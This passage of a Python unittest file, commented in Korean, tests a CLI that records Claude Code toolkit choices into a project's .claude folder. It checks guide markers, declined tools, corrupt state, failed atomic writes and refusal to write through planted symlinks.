        guide = Path(result["guide"])
        self.assertEqual(guide, self.project / ".claude" / "toolkit-guide.md")
        self.assertTrue(guide.read_text(encoding="utf-8").startswith("# 이 프로젝트의 클로드 코드 안내"))
        self.assertGreater(result["methods"], 0)  # 진짜 목록의 공통 분야 방법

    def test_record_cli_guide_uses_state_before_this_run(self):
        args = ("record", "--project", self.project, "--categories", "")
        self.run_main(*args)
        state_path = self.project / ".claude" / "toolkit-setup.json"
        data = json.loads(state_path.read_text(encoding="utf-8"))
        del data["seen"]["plan-mode"]  # 진짜 목록의 공통 분야 방법
        state_path.write_text(json.dumps(data), encoding="utf-8")
        code, out = self.run_main(*args)
        self.assertEqual(code, 0, out)
        text = Path(json.loads(out)["guide"]).read_text(encoding="utf-8")
        [line] = [l for l in text.splitlines() if "(새로 들어옴)" in l]
        self.assertIn("계획 모드", line)
        code, out = self.run_main(*args)
        self.assertNotIn("(새로 들어옴)", Path(json.loads(out)["guide"]).read_text(encoding="utf-8"))

    def test_record_cli_guide_drops_tool_declined_this_run(self):
        self.run_main("record", "--project", self.project, "--categories", "", "--accepted", "superpowers")
        code, out = self.run_main("record", "--project", self.project, "--categories", "", "--declined", "superpowers")
        self.assertEqual(code, 0, out)
        result = json.loads(out)
        self.assertEqual(result["tools"], 0)
        self.assertIn("고른 도구가 없다.", Path(result["guide"]).read_text(encoding="utf-8"))

    def test_record_cli_corrupt_state_writes_no_guide(self):
        path = self.project / ".claude" / "toolkit-setup.json"
        path.parent.mkdir(parents=True)
        path.write_text("{", encoding="utf-8")
        code, out = self.run_main("record", "--project", self.project, "--categories", "")
        self.assertEqual(code, 1)
        self.assertFalse((self.project / ".claude" / "toolkit-guide.md").exists())

    def test_record_cli_unknown_id_writes_nothing(self):
        code, out = self.run_main("record", "--project", self.project, "--categories", "", "--accepted", "nope")
        self.assertEqual(code, 1)
        self.assertFalse((self.project / ".claude").exists())

    def test_record_cli_does_not_write_through_links(self):
        """받아 온 저장소에 든 링크를 따라가 프로젝트 밖의 파일을 덮으면 안 된다."""
        outside = self.project / "outside"
        outside.write_text("precious", encoding="utf-8")
        folder = self.project / ".claude"
        folder.mkdir(exist_ok=True)
        for name in ("toolkit-guide.md", "toolkit-guide.md.tmp"):
            (folder / name).symlink_to(outside)
        self.assertEqual(self.run_main("record", "--project", self.project, "--categories", "")[0], 0)
        self.assertEqual(outside.read_text(encoding="utf-8"), "precious")
        self.assertFalse((folder / "toolkit-guide.md").is_symlink())

    def test_record_cli_guide_write_fails_keeps_old_state(self):
        args = ("record", "--project", self.project, "--categories", "")
        self.assertEqual(self.run_main(*args)[0], 0)
        state_path = self.project / ".claude" / "toolkit-setup.json"
        old = state_path.read_bytes()
        # 안내 문서 자리에 폴더가 있어 쓸 수 없다
        guide_path = self.project / ".claude" / "toolkit-guide.md"
        guide_path.unlink()
        guide_path.mkdir()
        code, out = self.run_main(*args, "--accepted", "superpowers")
        self.assertEqual(code, 1)
        self.assertIn("안내 문서", out)
        self.assertIn("고른 것도 적지 않았다", out)
        self.assertEqual(state_path.read_bytes(), old)

    def test_record_cli_state_write_fails_keeps_old_state_and_rerun_keeps_marks(self):
        args = ("record", "--project", self.project, "--categories", "")
        self.assertEqual(self.run_main(*args)[0], 0)
        state_path = self.project / ".claude" / "toolkit-setup.json"
        data = json.loads(state_path.read_text(encoding="utf-8"))
        del data["seen"]["plan-mode"]  # 진짜 목록의 공통 분야 방법
        state_path.write_text(json.dumps(data), encoding="utf-8")
        old = state_path.read_bytes()
        real_replace = merge_settings.os.replace

        def fail_state(src, dst):
            if Path(dst).name == "toolkit-setup.json":
                raise OSError("disk full")
            return real_replace(src, dst)

        with mock.patch.object(merge_settings.os, "replace", side_effect=fail_state):
            code, out = self.run_main(*args)
        self.assertEqual(code, 1)
        self.assertIn("안내 문서는 썼지만", out)
        self.assertIn("disk full", out)
        self.assertEqual(state_path.read_bytes(), old)  # 있던 기록은 그대로
        self.assertEqual(sorted(p.name for p in state_path.parent.iterdir()), ["toolkit-guide.md", "toolkit-setup.json"])
        guide_path = self.project / ".claude" / "toolkit-guide.md"
        self.assertIn("(새로 들어옴)", guide_path.read_text(encoding="utf-8"))
        # 고친 뒤 다시 실행하면 같은 문서가 나온다
        code, out = self.run_main(*args)
        self.assertEqual(code, 0, out)
        [line] = [l for l in guide_path.read_text(encoding="utf-8").splitlines() if "(새로 들어옴)" in l]
        self.assertIn("계획 모드", line)

    def test_unknown_category_cli_returns_1(self):
        code, out = self.run_main("recommend", "--project", self.project, "--categories", "frontend")
        self.assertEqual(code, 1)
        self.assertIn("web", out)


if __name__ == "__main__":
    unittest.main()
